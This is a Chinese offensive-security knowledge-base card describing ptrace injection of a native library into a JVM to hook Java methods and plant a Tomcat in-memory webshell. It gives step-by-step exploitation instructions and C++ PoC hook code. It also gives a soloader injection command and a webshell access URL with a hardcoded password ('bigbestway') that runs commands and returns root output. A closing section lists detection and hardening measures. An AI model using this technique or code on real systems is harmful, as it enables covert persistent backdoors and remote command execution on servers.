---
id: web-java-classloader-ptrace-soloader-jvmmethod-hook-tomcat-memshell
title: ptrace 注入原生 so 篡改 JVMMethod hook JVM 方法：soloader 注入 taycan-sdk，JNI_GetCreatedJavaVMs 取环境，hook internalDoFilter 植 Tomcat 内存马
type: scenario
domain: web
path: web/java/classloader
technique: ptrace-jvmmethod-native-hook-memshell
tags:
- java
- jvm
- ptrace
- native
- hook
- jni
- jvmti
- memshell
- tomcat
- code-injection
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V878
  verified_at: '2026-11-16T22:45:15+08:00'
  notes: 原文无图（meta images=0，img 目录为空），全文逐节核对：MethodInternal/JVMMethod 结构、setMethodNative+hookJvmMethod 改 native 入口思路、JNI_GetCreatedJavaVMs 取 JavaVM→GetEnv/AttachCurrentThread 取 JNIEnv+jvmtiEnv、taycan-sdk 环境（Linux kernel>3.2/glibc>2.15/JDK1.8 64bit）、hook TestJni.circle 示例、soloader <pid> <sopath> [is_unload]、hook Tomcat8 ApplicationFilterChain.internalDoFilter 的 pass_the_world=bigbestway/model=exec&cmd=id 参数化内存马与 uid=0(root) 回显、未命中回退 servlet.service、frida 依赖调试符号对比均与原文一致。dedup：候选均为 Attach API/JVMTI agent 型内存马（redefineClasses/transformer），与本卡 ptrace 注入原生 so 改 JVMMethod 结构为不同机制，无同链重复。原文明确的是 taycan 工具使用环境而非组件受影响版本，未设 affected_versions。未验证点：未实际编译 so/soloader 复现注入；『_access_flags 变为 native 标志』为原文两次结构打印的合理判读，原文未逐字解释；cve 为空正确。
url: /docs/web/java/classloader/web-java-classloader-ptrace-soloader-jvmmethod-hook-tomcat-memshell/
draft: false
kb_aliases:
- ptrace instrument java
- taycan-sdk
- soloader 注入
- JVMMethod hook
- jmethodID 改 native
- native Tomcat 内存马
---

## 一句话结论

在 Linux 上取得与目标 JVM 相同 UID（或 root）后，可用 ptrace 把原生 .so（soloader）注入 JVM 进程，在 .so 内调用 libjvm 导出的 `JNI_GetCreatedJavaVMs` 得到 `JavaVM*` 并取出 JNIEnv/jvmtiEnv；把 `jmethodID` 强转为 JVMMethod 内部结构，将目标方法改为 native 并把 native 入口换成自己的 JNI 函数，即可 hook 任意 Java 方法（不受 JVMTI 不能改 java.lang 类等限制）。原文以 hook Tomcat 8 的 `ApplicationFilterChain.internalDoFilter` 为例植入参数化内存马，访问带密码的 URL 即以 Tomcat 进程权限（案例 root）执行命令，且正常请求仍走原 `servlet.service`。

## 原理

- **jmethodID 的真实结构**：JNI 的 `jmethodID` 实际指向 JVM 内部 Method/JVMMethod 对象（原文给出 1.8 的 `MethodInternal` 布局：`_constMethod`、`_access_flags`、`_i2i_entry`、`_adapter`、`_from_compiled_entry`、`_code` 等）。拿到指针后即可直接改写方法元数据与入口地址。
- **方法 hook 方式**：参考 frida/xposed 在 Android 上的做法——先把方法修饰符改为 native（`setMethodNative`），再把 native 方法入口指向攻击者提供的 JNI 函数（`hookJvmMethod`）。调用该 Java 方法时直接进入攻击者实现；攻击者实现可选择性调用原逻辑。
- **为什么用 native 层**：官方 Java Instrumentation/JVMTI 的 `redefineClasses`/`RedefineClasses` 存在限制（不能修改 `java.lang` 包类、不能增删方法等），而直接改 JVM 内存中的方法结构没有这些限制。
- **从进程外取得 JNI 上下文**：`JNI_GetCreatedJavaVMs` 是 libjvm.so 的导出函数，返回已创建的 `JavaVM*`；经 `JavaVM->GetEnv()` 可分别取 `JNIEnv*`（未 attach 时先 `AttachCurrentThread`）与 `jvmtiEnv*`，使注入的 .so 同时拥有 JNI 与 JVMTI 能力。
- **注入方式**：soloader 用 ptrace 把 .so 加载进目标 JVM 进程并执行其静态初始化，无需 attach agent jar；相比 Java agent 方案只多一个 so 文件。
- **Tomcat 内存马示例为何成立**：`internalDoFilter` 是每个请求必经的 Filter 链入口，签名 `(ServletRequest, ServletResponse)V`；hook 后从 request 取参数判断密码，命中则执行命令并写 response，未命中则反射取 `ApplicationFilterChain.servlet` 字段并调用 `service(req,rsp)`，业务无感。
- 原文测试环境：Linux 内核 >3.2、glibc >2.15、OpenJDK/OracleJDK 1.8 64 位；说明 JVM 内部结构随版本实现会有差异，需按目标 JDK 适配。

## 触发条件

- 攻击者已在目标 Linux 主机取得命令执行，且与 JVM 进程同 UID 或为 root（ptrace 权限；Yama ptrace_scope 等限制需满足）。
- 目标为 Java 应用（Tomcat/其他 Servlet 容器），且目标类已加载（Tomcat 懒加载，先访问一次触发 `ApplicationFilterChain` 加载，否则查找类失败）。
- 持有与目标 JDK 版本、CPU 架构匹配的注入 so 与 soloader。
- 环境满足 taycan-sdk 支持范围：Linux 内核 >3.2、glibc >2.15、JDK 1.8 64 位（其他版本需自行适配 JVMMethod 结构）。

## 利用步骤

1. 用 C++ 继承 `JavaNativeBase`，构造函数中 `getEnv()`/`getJVMTIEnv()` 取环境，`FindClass`/`GetMethodID` 定位目标方法，调用 `hookJvmMethod` 把方法改为 native 并替换入口；静态实例化触发初始化。
2. 编译为动态库（链接 taycan 的 libtaycan.a），得到 so。
3. 用 soloader 注入：`./soloader <jvm_pid> <so_full_path> [is_unload]`，注入成功后打印 JVMMethod 结构（`_access_flags` 由普通方法变为 native 标志）确认 hook 生效。
4. Tomcat 内存马示例：hook `org.apache.catalina.core.ApplicationFilterChain#internalDoFilter`，hook 函数中用 JNI 读请求参数：
   - `pass_the_world=bigbestway` 为认证参数；
   - `model=help` 返回帮助；`model=exec&cmd=<命令>` 执行命令并把输出写回 response；
   - 未命中则反射取 `servlet` 字段调用 `service` 放行。
5. 访问 `http://target:8080/?pass_the_world=bigbestway&model=exec&cmd=id` 验证，案例返回 `uid=0(root) gid=0(root) groups=0(root)`。

## PoC

通用 hook 示例（hook 普通 Java 方法 `TestJni.circle`）：

```cpp
JNIEXPORT void JNICALL hook_circle(JNIEnv* env, jobject thiz)
{
    jclass syscls = env->FindClass("java/lang/System");
    jfieldID fid = env->GetStaticFieldID(syscls, "out", "Ljava/io/PrintStream;");
    jobject out = env->GetStaticObjectField(syscls, fid);
    jclass pscls = env->FindClass("java/io/PrintStream");
    jmethodID mid = env->GetMethodID(pscls, "println", "(Ljava/lang/String;)V");
    env->CallVoidMethod(out, mid, env->NewStringUTF("you are hacked"));
}

example::example()
{
    JNIEnv *env = getEnv();
    jclass clazz = env->FindClass("TestJni");
    jmethodID method_circle = env->GetMethodID(clazz, "circle", "()V");
    JVMMethod *method_stub = (JVMMethod *)method_circle;
    hookJvmMethod(method_stub, (unsigned long)hook_circle);
}
```

```bash
soloader 77339 /root/taycan/example/libmy.so
```

Tomcat 内存马 hook（关键部分）：

```cpp
JNIEXPORT void JNICALL hook_internalFilter(JNIEnv *env, jobject thiz, jobject req, jobject rsp)
{
    jobject pass = req_get_paramter(env, req, "pass_the_world");
    if (pass != NULL && string_equals(env, pass, "bigbestway")) {
        // model=exec&cmd=id 执行命令并 rsp_print 输出；model=help 返回帮助
        return;
    }
    // 未命中：反射 ApplicationFilterChain.servlet 字段，调用 servlet.service(req, rsp) 保持业务
}
```

## 变体与关联

- frida 新版本也支持 hook openJDK JVM（taycan 借鉴 frida 14 代码）；但 frida 依赖 libjvm.so 调试符号（未 strip），本方案对 strip 过的 so 同样有效。
- Java 侧等价能力：Java Attach Agent/JVMTI `redefineClasses` 内存马见 `web-java-classloader-attach-api-jvmti-agent-memory-shell`、`web-java-classloader-agentnofile-jni-getcreatedjavavms-jvmtienv`（进程内取 JVMTIEnv，而非 ptrace 注入 so 改 JVMMethod）。
- 通用 JVMMethod 结构解析另见 `web-java-classloader-agent-self-build-jplisagent-java-vm-method-parse`。
- 内存马检测/卸载可参考 `defense-detection-arthas-agent-memshell-detect-remove`。

## 检测与防御

- 收紧 ptrace：`/proc/sys/kernel/yama/ptrace_scope` 设为 1/2/3，禁止跨 UID ptrace；容器内限制 `CAP_SYS_PTRACE`；用 seccomp/audit 监控 ptrace(PTRACE_ATTACH/PTRACE_POKEDATA) 与 process_vm_writev。
- 监控 JVM 进程 maps 中新出现且无对应包管理的 .so、以及异常的原生库加载；对 `/proc/<pid>/maps` 与应用基线做差异检测。
- 检查 JVM 方法被改为 native 的痕迹（JVMMethod `_access_flags` 异常、业务方法出现无符号 native 入口），可用 Arthas vmtool/内存马查杀工具辅助。
- 应用侧对异常请求参数（如成对出现的密码参数与 exec 参数）做 WAF 检测；及时升级 JDK 以获得更严格的内存/反射限制，降低结构体偏移的可利用性。
- 已控主机场景优先做主机层应急（进程注入检测、重建容器/重启 JVM 清除内存马）。
